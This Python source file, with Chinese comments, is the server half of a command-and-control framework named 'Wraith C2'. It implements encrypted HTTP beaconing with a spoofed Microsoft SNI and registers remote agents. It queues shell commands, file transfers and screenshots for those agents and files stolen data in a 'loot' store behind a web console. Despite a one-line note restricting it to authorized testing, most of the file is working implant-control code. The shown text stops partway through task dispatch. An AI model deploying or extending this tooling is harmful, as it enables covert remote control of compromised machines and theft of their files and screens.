#!/usr/bin/env python3
"""
3c_server.py — Wraith C2 服务端 (适配 3c_3.0.c)
=================================================
协议: HTTP(S) + AEAD(ChaCha20-Poly1305) + HKDF-SHA256
消息: hex_type\\nkey=val\\nkey=val\\n\\n

用法:
  python 3c_server.py [options]

选项:
  --host HOST       监听地址 (默认 0.0.0.0)
  --port PORT       HTTP 端口 (默认 8080)
  --token TOKEN     认证令牌 (默认从环境变量 C2_TOKEN 读取)
  --no-web          禁用 Web GUI

⚠️ 仅限授权安全测试 / 安全研究 / 红蓝对抗教学
"""

import sys, os, json, struct, hashlib, hmac, base64, time, threading, re
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs
from io import BytesIO
import socket

# =============================================================================
# ChaCha20-Poly1305 AEAD (RFC 8439) — 纯 Python 实现
# 与 3c_3.0.c §2 完全对应
# =============================================================================

def _rotl32(v, c):
    return ((v << c) | (v >> (32 - c))) & 0xFFFFFFFF

def _r32le(s):
    return s[0] | (s[1] << 8) | (s[2] << 16) | (s[3] << 24)

def _w32le(v):
    return bytes([v & 0xFF, (v >> 8) & 0xFF, (v >> 16) & 0xFF, (v >> 24) & 0xFF])

def _qr(x, a, b, c, d):
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl32(x[d], 16)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl32(x[b], 12)
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl32(x[d], 8)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl32(x[b], 7)

class ChaCha20:
    """ChaCha20 流密码"""
    def __init__(self, key, nonce, counter=0):
        self.s = [0] * 16
        self.s[0] = 0x61707865; self.s[1] = 0x3320646e
        self.s[2] = 0x79622d32; self.s[3] = 0x6b206574
        self.s[4] = _r32le(key[0:4]); self.s[5] = _r32le(key[4:8])
        self.s[6] = _r32le(key[8:12]); self.s[7] = _r32le(key[12:16])
        self.s[8] = _r32le(key[16:20]); self.s[9] = _r32le(key[20:24])
        self.s[10] = _r32le(key[24:28]); self.s[11] = _r32le(key[28:32])
        self.s[12] = counter
        self.s[13] = _r32le(nonce[0:4]); self.s[14] = _r32le(nonce[4:8])
        self.s[15] = _r32le(nonce[8:12])
        self.pos = 64
        self.blk = bytearray(64)

    def _block(self):
        x = [a for a in self.s]  # copy
        for _ in range(10):
            _qr(x, 0, 4, 8, 12)
            _qr(x, 1, 5, 9, 13)
            _qr(x, 2, 6, 10, 14)
            _qr(x, 3, 7, 11, 15)
            _qr(x, 0, 5, 10, 15)
            _qr(x, 1, 6, 11, 12)
            _qr(x, 2, 7, 8, 13)
            _qr(x, 3, 4, 9, 14)
        for i in range(16):
            v = (x[i] + self.s[i]) & 0xFFFFFFFF
            self.blk[i * 4:(i + 1) * 4] = _w32le(v)
        self.s[12] = (self.s[12] + 1) & 0xFFFFFFFF
        self.pos = 0

    def xor(self, data):
        out = bytearray(len(data))
        for i in range(len(data)):
            if self.pos >= 64: self._block()
            out[i] = data[i] ^ self.blk[self.pos]
            self.pos += 1
        return bytes(out)

def poly1305_mac(key, msg):
    """Poly1305 MAC — RFC 8439 (130-bit 大整数实现)"""
    rb = bytearray(key[0:16])
    rb[3] &= 15; rb[7] &= 15; rb[11] &= 15; rb[15] &= 15
    rb[4] &= 252; rb[8] &= 252; rb[12] &= 252
    r = int.from_bytes(bytes(rb), 'little')
    s = int.from_bytes(key[16:32], 'little')
    p = (1 << 130) - 5
    h = 0
    i = 0
    while i < len(msg):
        chunk = msg[i:i + 16]
        n = int.from_bytes(chunk + b'\x01', 'little')
        h = ((h + n) * r) % p
        i += 16
    return ((h + s) % (1 << 128)).to_bytes(16, 'little')

CC_NONCE = 12
POLY_TAG = 16

def aead_encrypt(key, nonce, aad, plaintext):
    """ChaCha20-Poly1305 AEAD 加密"""
    # 生成 Poly1305 密钥
    cc0 = ChaCha20(key, nonce, 0)
    poly_key = cc0.xor(bytes(64))[:32]

    # 加密
    cc1 = ChaCha20(key, nonce, 1)
    ciphertext = cc1.xor(plaintext)

    # MAC: RFC 8439 — aad || pad16(aad) || ct || pad16(ct) || le64(aad_len) || le64(ct_len)
    mac_input = bytearray()
    mac_input += aad
    while len(mac_input) % 16 != 0: mac_input.append(0)
    mac_input += ciphertext
    while len(mac_input) % 16 != 0: mac_input.append(0)
    mac_input += struct.pack('<Q', len(aad))
    mac_input += struct.pack('<Q', len(plaintext))

    tag = poly1305_mac(poly_key, bytes(mac_input))
    return ciphertext, tag

def aead_decrypt(key, nonce, aad, ciphertext, tag):
    """ChaCha20-Poly1305 AEAD 解密, 验证失败返回 None"""
    cc0 = ChaCha20(key, nonce, 0)
    poly_key = cc0.xor(bytes(64))[:32]

    mac_input = bytearray()
    mac_input += aad
    while len(mac_input) % 16 != 0: mac_input.append(0)
    mac_input += ciphertext
    while len(mac_input) % 16 != 0: mac_input.append(0)
    mac_input += struct.pack('<Q', len(aad))
    mac_input += struct.pack('<Q', len(ciphertext))

    expected_tag = poly1305_mac(poly_key, bytes(mac_input))
    if tag != expected_tag:
        return None  # 验证失败

    cc1 = ChaCha20(key, nonce, 1)
    return cc1.xor(ciphertext)

# =============================================================================
# SHA256 + HKDF — 与 3c_3.0.c §3 完全对应
# =============================================================================

def derive_key(token, salt):
    """HKDF 派生: prk = HMAC-SHA256(salt, token), ok = HMAC(prk, \\x01) ^ prk"""
    prk = hmac.new(salt, token.encode(), hashlib.sha256).digest()
    ok = hmac.new(prk, b'\x01', hashlib.sha256).digest()
    return bytes(a ^ b for a, b in zip(ok, prk))

# =============================================================================
# Base64 URL-safe — 与 3c_3.0.c §5 对应
# =============================================================================

B64_TABLE = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"

def b64enc(data):
    """Base64 URL-safe 编码"""
    n = len(data)
    ol = ((n + 2) // 3) * 4
    o = []
    for i in range(0, n, 3):
        v = (data[i] << 16)
        if i + 1 < n: v |= data[i + 1] << 8
        if i + 2 < n: v |= data[i + 2]
        o.append(B64_TABLE[(v >> 18) & 0x3F])
        o.append(B64_TABLE[(v >> 12) & 0x3F])
        o.append(B64_TABLE[(v >> 6) & 0x3F] if i + 1 < n else '=')
        o.append(B64_TABLE[v & 0x3F] if i + 2 < n else '=')
    return ''.join(o)

def b64dec(s):
    """Base64 URL-safe 解码"""
    s = s.rstrip('\r\n').rstrip('=')
    dt = {c: i for i, c in enumerate(B64_TABLE)}
    dt['='] = 0
    out = bytearray()
    for i in range(0, len(s), 4):
        v = 0; valid = 0
        for j in range(4):
            if i + j >= len(s): break
            c = s[i + j]
            if c in ('=', '\r', '\n'): break
            if c in dt: v = (v << 6) | dt[c]; valid += 1
        if valid >= 4:
            out.append((v >> 16) & 0xFF)
            out.append((v >> 8) & 0xFF)
            out.append(v & 0xFF)
        elif valid == 3:
            out.append((v >> 10) & 0xFF)
            out.append((v >> 2) & 0xFF)
        elif valid == 2:
            out.append((v >> 4) & 0xFF)
    return bytes(out)

# =============================================================================
# 协议消息
# =============================================================================

MSG_NOOP     = 0x00
MSG_EXEC     = 0x10
MSG_RESULT   = 0x11
MSG_SLEEP    = 0x30
MSG_FILE_DL  = 0x40
MSG_FILE_UL  = 0x41
MSG_FILE_DAT = 0x42
MSG_SCREEN   = 0x50
MSG_PROXY    = 0x60
MSG_MODULE   = 0x70
MSG_EXIT     = 0xFF

def pack_msg(msg_type, kvs=None):
    """打包消息: hex_type\\nkey=val\\n...\\n\\n"""
    parts = [f"{msg_type:02X}"]
    if kvs:
        for k, v in kvs.items():
            parts.append(f"{k}={v}")
    return ('\n'.join(parts) + '\n\n').encode()

def parse_msg(data):
    """解析消息: 返回 (msg_type, kvs_dict)"""
    try:
        text = data.decode('latin-1')
        lines = text.split('\n')
        if len(lines) < 2: return None
        msg_type = int(lines[0], 16)
        kvs = {}
        for line in lines[1:]:
            if '=' in line:
                k, v = line.split('=', 1)
                kvs[k] = v
        return msg_type, kvs
    except:
        return None

# =============================================================================
# Agent 管理
# =============================================================================

AAD_STR = b"c2/v3"

class Agent:
    def __init__(self, agent_id, remote_ip, hostname, os_name, arch, session_key):
        self.agent_id = agent_id
        self.remote_ip = remote_ip
        self.hostname = hostname
        self.os_name = os_name
        self.arch = arch
        self.session_key = session_key  # AEAD 密钥 (32 bytes)
        self.last_seen = time.time()
        self.first_seen = time.time()
        self.online = True
        self.notes = ""
        self.tasks = []          # 待发送任务 [(type, kvs), ...]
        self.result_kinds = []   # 每个任务对应的预期结果类型 (FIFO)
        self.results = []        # 收到的命令结果 [{"time":, "type":, "data":, "size":}, ...]
        self.lp_interval = 45    # 当前长轮询间隔
        # 最近一次下发任务对应的结果类型 (result/download/screenshot)
        self.pending_result_kind = "result"
        self.pending_result_path = None

class AgentManager:
    def __init__(self):
        self.agents = {}  # agent_id → Agent
        self.lock = threading.Lock()

    def get_or_create(self, agent_id, remote_ip, session_key, metadata=None):
        with self.lock:
            if agent_id in self.agents:
                a = self.agents[agent_id]
                a.last_seen = time.time()
                a.online = True
                a.remote_ip = remote_ip
                a.session_key = session_key
                return a

            # 新 agent
            hn = metadata.get('host', 'unknown') if metadata else 'unknown'
            osn = metadata.get('os', 'Linux') if metadata else 'Linux'
            arch = metadata.get('arch', 'x86_64') if metadata else 'x86_64'
            a = Agent(agent_id, remote_ip, hn, osn, arch, session_key)
            self.agents[agent_id] = a
            _notify(f"[+] NEW AGENT: {agent_id[:12]}... {hn} ({osn}/{arch}) from {remote_ip}")
            return a

    def add_task(self, agent_id, task_type, kvs=None, result_kind="result", result_path=None):
        with self.lock:
            if agent_id in self.agents:
                a = self.agents[agent_id]
                a.tasks.append((task_type, kvs or {}))
                a.result_kinds.append(result_kind)
                a.pending_result_kind = result_kind
                a.pending_result_path = result_path
                return True
        return False

    def pop_task(self, agent_id):
        with self.lock:
            if agent_id in self.agents and self.agents[agent_id].tasks:
                a = self.agents[agent_id]
                kind = a.result_kinds.pop(0) if a.result_kinds else "result"
                return a.tasks.pop(0), kind
        return None, None

    def clear_tasks(self, agent_id):
        with self.lock:
            if agent_id in self.agents:
                n = len(self.agents[agent_id].tasks)
                self.agents[agent_id].tasks.clear()
                self.agents[agent_id].result_kinds.clear()
                return n
        return 0

    def remove(self, agent_id):
        with self.lock:
            return self.agents.pop(agent_id, None) is not None

    def add_result(self, agent_id, result):
        with self.lock:
            if agent_id in self.agents:
                self.agents[agent_id].results.append(result)

    def list_agents(self):
        with self.lock:
            return [(aid, a) for aid, a in self.agents.items()]

    def get(self, agent_id):
        with self.lock:
            return self.agents.get(agent_id)

    def offline_check(self, timeout=300):
        with self.lock:
            now = time.time()
            for a in self.agents.values():
                if a.online and (now - a.last_seen) > timeout:
                    a.online = False

# =============================================================================
# HTTP Handler
# =============================================================================

agents = AgentManager()

# =============================================================================
# Loot 管理 (下载文件 / 截屏 落盘与索引)
# =============================================================================

LOOT_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "loot")

class LootManager:
    def __init__(self, base_dir):
        self.base_dir = base_dir
        self.index = []           # 有序列表 [{id, kind, name, size, agent_id, hostname, time, sha256, relpath}]
        self.lock = threading.Lock()
        for sub in ("downloads", "screenshots"):
            os.makedirs(os.path.join(base_dir, sub), exist_ok=True)
        self._load_index()

    def _load_index(self):
        p = os.path.join(self.base_dir, "index.json")
        try:
            with open(p, encoding="utf-8") as f:
                self.index = json.load(f)
        except (OSError, ValueError):
            self.index = []

    def _save_index(self):
        p = os.path.join(self.base_dir, "index.json")
        tmp = p + ".tmp"
        try:
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(self.index, f, ensure_ascii=False)
            os.replace(tmp, p)
        except OSError:
            pass

    def add(self, kind, name, data, agent_id, hostname):
        ext = ""
        if kind == "screenshot":
            ext = ".png" if not (name or "").endswith((".png", ".jpg", ".jpeg")) else ""
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", os.path.basename(name or "unknown"))
        stamp = time.strftime("%Y%m%d_%H%M%S")
        sha = hashlib.sha256(data).hexdigest()[:12]
        item_id = f"{kind[0]}-{stamp}-{sha}"
        fname = f"{item_id}_{safe}{ext}" if safe else f"{item_id}{ext}"
        relpath = os.path.join("downloads" if kind == "download" else "screenshots", fname)
        abspath = os.path.join(self.base_dir, relpath)
        with open(abspath, "wb") as f:
            f.write(data)
        entry = {
            "id": item_id, "kind": kind, "name": name, "size": len(data),
            "agent_id": agent_id, "hostname": hostname,
            "time": time.time(), "sha256": sha, "relpath": relpath,
        }
        with self.lock:
            self.index.insert(0, entry)
            self.index = self.index[:500]
            self._save_index()
        return entry

    def list(self, agent_id=None):
        with self.lock:
            items = [dict(e) for e in self.index]
        if agent_id:
            items = [e for e in items if e["agent_id"] == agent_id]
        return items

    def get(self, item_id):
        with self.lock:
            for e in self.index:
                if e["id"] == item_id:
                    return dict(e)
        return None

    def remove(self, item_id):
        ent = self.get(item_id)
        if not ent:
            return False
        try:
            os.remove(os.path.join(self.base_dir, ent["relpath"]))
        except OSError:
            pass
        with self.lock:
            self.index = [e for e in self.index if e["id"] != item_id]
            self._save_index()
        return True

loot = LootManager(LOOT_DIR)

# 后台线程安全输出: 打印后重绘 CLI 提示符 (避免刷掉 C2> )
_cli_active = False

def _notify(msg):
    sys.stdout.write("\r" + msg + "\n")
    if _cli_active:
        sys.stdout.write("C2> ")
        sys.stdout.flush()

class C2Handler(BaseHTTPRequestHandler):
    """HTTP C2 请求处理器 — 对应 3c_3.0.c 的 _http_roundtrip"""
    protocol_version = "HTTP/1.1"   # 保持 keep-alive 长连接

    def log_message(self, format, *args):
        # 静默日志
        pass

    def _safe_write(self, data):
        """写响应, 客户端提前断开时静默忽略 (避免 traceback 刷屏)"""
        try:
            self.wfile.write(data)
        except (ConnectionAbortedError, ConnectionResetError,
                BrokenPipeError, OSError, socket.timeout):
            pass

    def _derive_agent_key(self, hostname):
        """从 token + hostname + SNI 派生 session key"""
        token = getattr(self.server, 'token', os.environ.get("C2_TOKEN", 'default-token'))
        sni = getattr(self.server, 'sni', 'www.microsoft.com')
        salt = hashlib.sha256((hostname + sni).encode()).digest()
        return derive_key(token, salt)

    def _decrypt_request(self, body):
        """解密客户端请求: nonce(12) + ciphertext + tag(16)"""
        if len(body) < CC_NONCE + POLY_TAG:
            return None
        nonce = body[:CC_NONCE]
        ct = body[CC_NONCE:len(body) - POLY_TAG]
        tag = body[len(body) - POLY_TAG:]
        # 使用默认 key 尝试解密 (后续可从 agent_id 查出实际 key)
        # 实际: 先尝试用已知 agent 的 key
        for aid, a in agents.agents.items():
            pt = aead_decrypt(a.session_key, nonce, AAD_STR, ct, tag)
            if pt is not None:
                return aid, pt
        return None

    def _encrypt_response(self, session_key, plaintext):
        """加密服务端响应"""
        nonce = os.urandom(CC_NONCE)
        ct, tag = aead_encrypt(session_key, nonce, AAD_STR, plaintext)
        return nonce + ct + tag

    def _send_c2_response(self, agent, resp_body):
        """发送 C2 响应"""
        encrypted = self._encrypt_response(agent.session_key, resp_body)
        b64_body = b64enc(encrypted)
        response = f"data={b64_body}"
        self.send_response(200)
        self.send_header("Content-Type", "application/x-www-form-urlencoded")
        self.send_header("Content-Length", str(len(response)))
        self.send_header("Connection", "keep-alive")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self._safe_write(response.encode())

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, PATCH, DELETE, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.end_headers()

    def do_GET(self):
        self._handle()

    def do_POST(self):
        self._handle()

    def do_PATCH(self):
        self._handle()

    def do_DELETE(self):
        self._handle()

    def _handle(self):
        path = urlparse(self.path).path

        # C2 数据端点
        if path in ("/api/v1/stream", "/api/v1/events"):
            return self._handle_c2()

        # Web GUI 静态文件
        if path == "/" or path == "":
            return self._serve_static("/index.html")
        if path.startswith("/webui/") or path.startswith("/css/") or path.startswith("/js/") or path.startswith("/assets/"):
            return self._serve_static(path)
        if path == "/api/agents" and self.command == "GET":
            return self._api_agents()
        if path == "/api/status":
            return self._api_server_status()
        if path == "/api/loot":
            return self._api_loot()
        if path.startswith("/api/loot/"):
            return self._api_loot_item(path[len("/api/loot/"):])
        if path.startswith("/api/cmd"):
            return self._api_cmd()
        if path.startswith("/api/result"):
            return self._api_get_results()
        # /api/agents/<id>[/tasks]
        m = re.match(r"^/api/agents/([^/]+)(/tasks)?$", path)
        if m:
            agent_id = m.group(1)
            if m.group(2):
                return self._api_agent_tasks(agent_id)
            return self._api_agent_item(agent_id)

        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", "2")
        self.end_headers()
        self._safe_write(b"OK")

    def _handle_c2(self):
        """核心 C2 请求处理"""
        body_len = int(self.headers.get("Content-Length", 0))
        try:
            raw_body = self.rfile.read(body_len) if body_len > 0 else b""
        except (ConnectionAbortedError, ConnectionResetError, BrokenPipeError, OSError):
            return

        # 检查是否是加密 C2 数据
        encrypted = None

        # data=<base64> 格式（优先判断，因为 base64 后长度可能 >= CC_NONCE+POLY_TAG）
        if raw_body.startswith(b"data="):
            try:
                encrypted = b64dec(raw_body[5:].decode())
            except:
                pass

        # 直接原始二进制
        if encrypted is None and len(raw_body) >= CC_NONCE + POLY_TAG:
            encrypted = raw_body

        if encrypted is None or len(encrypted) < CC_NONCE + POLY_TAG:
            self.send_response(400)
            self.send_header("Content-Length", "0")
            self.send_header("Connection", "keep-alive")
            self.end_headers()
            return

        # 尝试用已知 agent 的 key 解密
        nonce = encrypted[:CC_NONCE]
        ct = encrypted[CC_NONCE:len(encrypted) - POLY_TAG]
        tag = encrypted[len(encrypted) - POLY_TAG:]

        found_agent = None
        found_plaintext = None
        with agents.lock:
            for aid, a in agents.agents.items():
                pt = aead_decrypt(a.session_key, nonce, AAD_STR, ct, tag)
                if pt is not None:
                    found_agent = a
                    found_plaintext = pt
                    break

        if found_agent is None:
            # 可能是新 agent — 尝试用默认 key 猜 hostname
            token = getattr(self.server, 'token', os.environ.get("C2_TOKEN", 'default-token'))
            sni = getattr(self.server, 'sni', 'www.microsoft.com')
            guesses = ["unknown", "localhost", "ubuntu", "debian", "centos",
                       "kali", "kali-linux", "parrot", "DESKTOP-"]
            # 优先用 --hostname 指定值 (局域网测试)
            eh = getattr(self.server, 'expected_hostname', '')
            if eh and eh not in guesses:
                guesses.insert(0, eh)
            for host_guess in guesses:
                sk = derive_key(token, hashlib.sha256(
                    (host_guess + sni).encode()).digest())
                pt = aead_decrypt(sk, nonce, AAD_STR, ct, tag)
                if pt is not None:
                    # 新 agent 注册
                    msg = parse_msg(pt)
                    if msg:
                        agent_id = hashlib.sha256(os.urandom(16)).hexdigest()[:32]
                        # hostname 优先用消息里带的 host, 否则用 --hostname 指定值
                        meta = dict(msg[1])
                        if 'host' not in meta:
                            meta['host'] = getattr(self.server, 'expected_hostname', '') or 'unknown'
                        found_agent = agents.get_or_create(
                            agent_id, self.client_address[0], sk, meta)
                        found_plaintext = pt
                    break

        if found_agent is None:
            self.send_response(403)
            self.send_header("Content-Length", "0")
            self.send_header("Connection", "keep-alive")
            self.end_headers()
            return

        # 解析客户端消息
        msg = parse_msg(found_plaintext)
        if msg is None:
            # 可能是纯 NOOP 心跳
            resp = pack_msg(MSG_NOOP)
            self._send_c2_response(found_agent, resp)
            return

        msg_type, kvs = msg
        found_agent.last_seen = time.time()

        # 处理每条消息
        if msg_type == MSG_RESULT and 'data' in kvs:
            # 结果上报 — 解密 data 字段
            try:
                enc_result = b64dec(kvs['data'])
                if len(enc_result) >= CC_NONCE + POLY_TAG:
                    rnonce = enc_result[:CC_NONCE]
                    rct = enc_result[CC_NONCE:len(enc_result) - POLY_TAG]
                    rtag = enc_result[len(enc_result) - POLY_TAG:]
                    result_pt = aead_decrypt(found_agent.session_key, rnonce, AAD_STR, rct, rtag)
                    if result_pt is not None:
                        self._route_result(found_agent, result_pt)
            except:
                pass

        elif msg_type == MSG_NOOP:
            # 心跳 — 更新元数据
            if 'host' in kvs:
                found_agent.hostname = kvs['host']

        # 决定响应
        task, task_kind = agents.pop_task(found_agent.agent_id)
        if task:
            task_type, task_kvs = task
            resp = pack_msg(task_type, task_kvs)
            found_agent.pending_result_kind = task_kind
            found_agent.pending_result_path = task_kvs.get("path")
            action = f"0x{task_type:02X}"
            if task_type == MSG_EXEC and 'cmd' in task_kvs:
                action = f"exec: {task_kvs['cmd'][:40]}"
        else:
            resp = pack_msg(MSG_NOOP)

        self._send_c2_response(found_agent, resp)

    def _route_result(self, agent, result_pt):
        """按最近下发的任务类型, 将结果分流到 命令回显/文件落盘/截屏."""
        kind = getattr(agent, "pending_result_kind", "result")
        name = getattr(agent, "pending_result_path", None)
        if kind == "download":
            fname = os.path.basename(name or "download")
            loot.add("download", fname, result_pt, agent.agent_id, agent.hostname)
            _notify(f"[loot] DOWNLOAD {fname} ({len(result_pt)}B) from {agent.hostname}")
        elif kind == "screenshot":
            loot.add("screenshot", "screenshot.png", result_pt, agent.agent_id, agent.hostname)
            _notify(f"[loot] SCREENSHOT {len(result_pt)}B from {agent.hostname}")
        else:
            agents.add_result(agent.agent_id, {
                "time": time.strftime("%H:%M:%S"),
                "type": "result",
                "data": result_pt.decode('latin-1', errors='replace')[:4096],
                "size": len(result_pt)
            })
            _notify(f"[result] {agent.hostname} ({len(result_pt)}B)")
        # 单次配对, 消费后复位
        agent.pending_result_kind = "result"
        agent.pending_result_path = None

    # ── Web GUI ──

    # ── Web GUI (静态文件) ──

    # 静态资源根目录 (webui/), 与 3c_server.py 同目录
    _WEBUI_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "webui")

    _MIME = {
        ".html": "text/html; charset=utf-8",
        ".css":  "text/css; charset=utf-8",
        ".js":   "application/javascript; charset=utf-8",
        ".svg":  "image/svg+xml",
        ".png":  "image/png",
        ".ico":  "image/x-icon",
        ".json": "application/json",
        ".woff": "font/woff", ".woff2": "font/woff2",
    }

    def _serve_static(self, urlpath):
        """Serve a file from webui/ (path traversal safe)."""
        rel = urlpath.lstrip("/")
        # allow e.g. /webui/index.html, /css/main.css, /js/app.js, /assets/...
        for prefix in ("webui/",):
            if rel.startswith(prefix):
                rel = rel[len(prefix):]
                break
        if not rel or rel.endswith("/"):
            rel = "index.html"
        if rel.startswith("/") or ".." in rel.split("/"):
            return self._send_bytes(b"", "text/plain", 403)
        fpath = os.path.realpath(os.path.join(self._WEBUI_DIR, rel))
        if not fpath.startswith(os.path.realpath(self._WEBUI_DIR) + os.sep):
            return self._send_bytes(b"", "text/plain", 403)
        try:
            with open(fpath, "rb") as f:
                data = f.read()
        except (OSError, IOError):
            return self._send_bytes(b"Not found", "text/plain", 404)
        ext = os.path.splitext(fpath)[1].lower()
        return self._send_bytes(data, self._MIME.get(ext, "application/octet-stream"), 200)

    def _send_bytes(self, data, content_type, code=200):
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self._safe_write(data)

    def _api_agents(self):
        data = []
        with agents.lock:
            snapshot = [(aid, a) for aid, a in agents.agents.items()]
        for aid, a in snapshot:
            data.append({
                "id": aid, "hostname": a.hostname, "os": a.os_name,
                "arch": a.arch, "ip": a.remote_ip, "online": a.online,
                "last_seen": time.strftime("%H:%M:%S", time.localtime(a.last_seen)),
                "last_seen_ts": a.last_seen,
                "first_seen_ts": a.first_seen,
                "lp": a.lp_interval,
                "pending_tasks": len(a.tasks),
                "pending_kind": a.pending_result_kind,
                "results": len(a.results),
                "notes": a.notes,
            })
        resp = json.dumps({"agents": data}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(resp)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self._safe_write(resp)

    def _api_cmd(self):
        body_len = int(self.headers.get("Content-Length", 0))
        try:
            data = json.loads(self.rfile.read(body_len))
        except (ConnectionAbortedError, ConnectionResetError, BrokenPipeError, OSError):
            return
        agent_id = data.get("agent_id", "")
        command = data.get("command", "").strip()
        ok, msg = dispatch_command(agent_id, command)
        resp = json.dumps({"ok": ok, "msg": msg}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(resp)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self._safe_write(resp)

    def _api_get_results(self):
        q = parse_qs(urlparse(self.path).query)
        agent_id = q.get("id", q.get("agent_id", [""]))[0]
        fmt = q.get("format", ["json"])[0].lower()
        a = agents.get(agent_id)
        results = a.results[-200:] if a else []
        if fmt == "csv":
            import csv
            from io import StringIO
            buf = StringIO()
            w = csv.writer(buf)
            w.writerow(["time", "size", "data"])
            for r in results:
                w.writerow([r.get("time", ""), r.get("size", ""), r.get("data", "")])
            return self._send_bytes(buf.getvalue().encode("utf-8-sig"),
                                    "text/csv; charset=utf-8", 200)
        data = json.dumps({"results": results}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self._safe_write(data)

    # ── 扩展 REST: loot / 任务 / 单 agent 管理 ──

    def _json(self, obj, code=200):
        resp = json.dumps(obj, ensure_ascii=False).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(resp)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self._safe_write(resp)

    def _read_json(self):
        body_len = int(self.headers.get("Content-Length", 0))
        try:
            raw = self.rfile.read(body_len) if body_len > 0 else b"{}"
            if not raw:
                return {}
            return json.loads(raw.decode("utf-8"))
        except (ConnectionAbortedError, ConnectionResetError, BrokenPipeError, OSError, ValueError):
            return None

    def _api_loot(self):
        q = parse_qs(urlparse(self.path).query)
        aid = q.get("agent_id", [""])[0] or None
        return self._json({"loot": loot.list(aid)})

    def _api_loot_item(self, item_id):
        if self.command in ("DELETE",):
            return self._json({"ok": loot.remove(item_id)})
        ent = loot.get(item_id)
        if not ent:
            return self._json({"error": "not found"}, 404)
        try:
            with open(os.path.join(LOOT_DIR, ent["relpath"]), "rb") as f:
                data = f.read()
        except OSError:
            return self._json({"error": "file missing"}, 404)
        ctype = "image/png" if ent["kind"] == "screenshot" else "application/octet-stream"
        disp = "inline" if ent["kind"] == "screenshot" else "attachment"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition",
                         f'{disp}; filename="{os.path.basename(ent["relpath"])}"')
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self._safe_write(data)

    def _api_agent_item(self, agent_id):
        a = agents.get(agent_id)
        if not a and self.command not in ("DELETE",):
            return self._json({"error": "not found"}, 404)
        if self.command == "DELETE":
            return self._json({"ok": agents.remove(agent_id)})
        if self.command == "PATCH":
            body = self._read_json()
            if body is None:
                return self._json({"error": "bad json"}, 400)
            if "notes" in body:
                a.notes = str(body["notes"])[:500]
            if "lp" in body:
                try:
                    lp = int(body["lp"])
                    if 30 <= lp <= 86400:
                        a.lp_interval = lp
                        agents.add_task(agent_id, MSG_SLEEP, {"sec": str(lp)})
                except (ValueError, TypeError):
                    pass
            return self._json({"ok": True, "agent": self._agent_dict(a)})
        return self._json(self._agent_dict(a))

    @staticmethod
    def _agent_dict(a):
        return {
            "id": a.agent_id, "hostname": a.hostname, "os": a.os_name,
            "arch": a.arch, "ip": a.remote_ip, "online": a.online,
            "last_seen_ts": a.last_seen, "first_seen_ts": a.first_seen,
            "lp": a.lp_interval, "pending_tasks": len(a.tasks),
            "pending_kind": a.pending_result_kind, "notes": a.notes,
        }

    def _api_agent_tasks(self, agent_id):
        a = agents.get(agent_id)
        if not a:
            return self._json({"error": "not found"}, 404)
        if self.command == "DELETE":
            return self._json({"ok": True, "cleared": agents.clear_tasks(agent_id)})
        if self.command == "GET":
            with agents.lock:
                pending = [{"type": t, "kvs": k} for t, k in a.tasks]
            return self._json({"ok": True, "pending_tasks": pending})
        body = self._read_json()
        if body is None:
            return self._json({"error": "bad json"}, 400)
        ok, msg = _dispatch_task(agent_id, body)
        if not ok:
            return self._json({"error": msg}, 404 if "not found" in msg else 422)
        with agents.lock:
            pending = [{"type": t, "kvs": k} for t, k in a.tasks]
        return self._json({"ok": True, "msg": msg, "pending_tasks": pending})

    def _api_server_status(self):
        online = sum(1 for _, a in agents.list_agents() if a.online)
        return self._json({
            "status": "ok", "agents": len(agents.agents), "online": online,
            "loot": len(loot.index), "version": "4.0-web",
            "time": time.time(),
        })


# =============================================================================
# CLI 命令分发
# =============================================================================

def _dispatch_task(agent_id, body):
    """结构化任务下发 (供 /api/agents/<id>/tasks 使用).
    body: {"type": "exec"|"sleep"|"download"|"upload"|"screenshot"|"exit", ...}
    """
    if not isinstance(body, dict):
        return False, "body must be JSON object"
    a = agents.get(agent_id)
    if not a:
        return False, f"Agent not found"
    task_type = str(body.get("type", "")).strip().lower()
    if task_type in ("exec", "cmd", "command"):
        cmd = str(body.get("command", body.get("cmd", "")))
        if not cmd:
            return False, "command required"
        agents.add_task(agent_id, MSG_EXEC, {"cmd": cmd})
        return True, f"Queued EXEC: {cmd[:60]}"
    if task_type == "sleep":
        try:
            sec = int(body.get("seconds", body.get("sec", 60)))
        except (ValueError, TypeError):
            return False, "invalid seconds"
        if not (30 <= sec <= 86400):
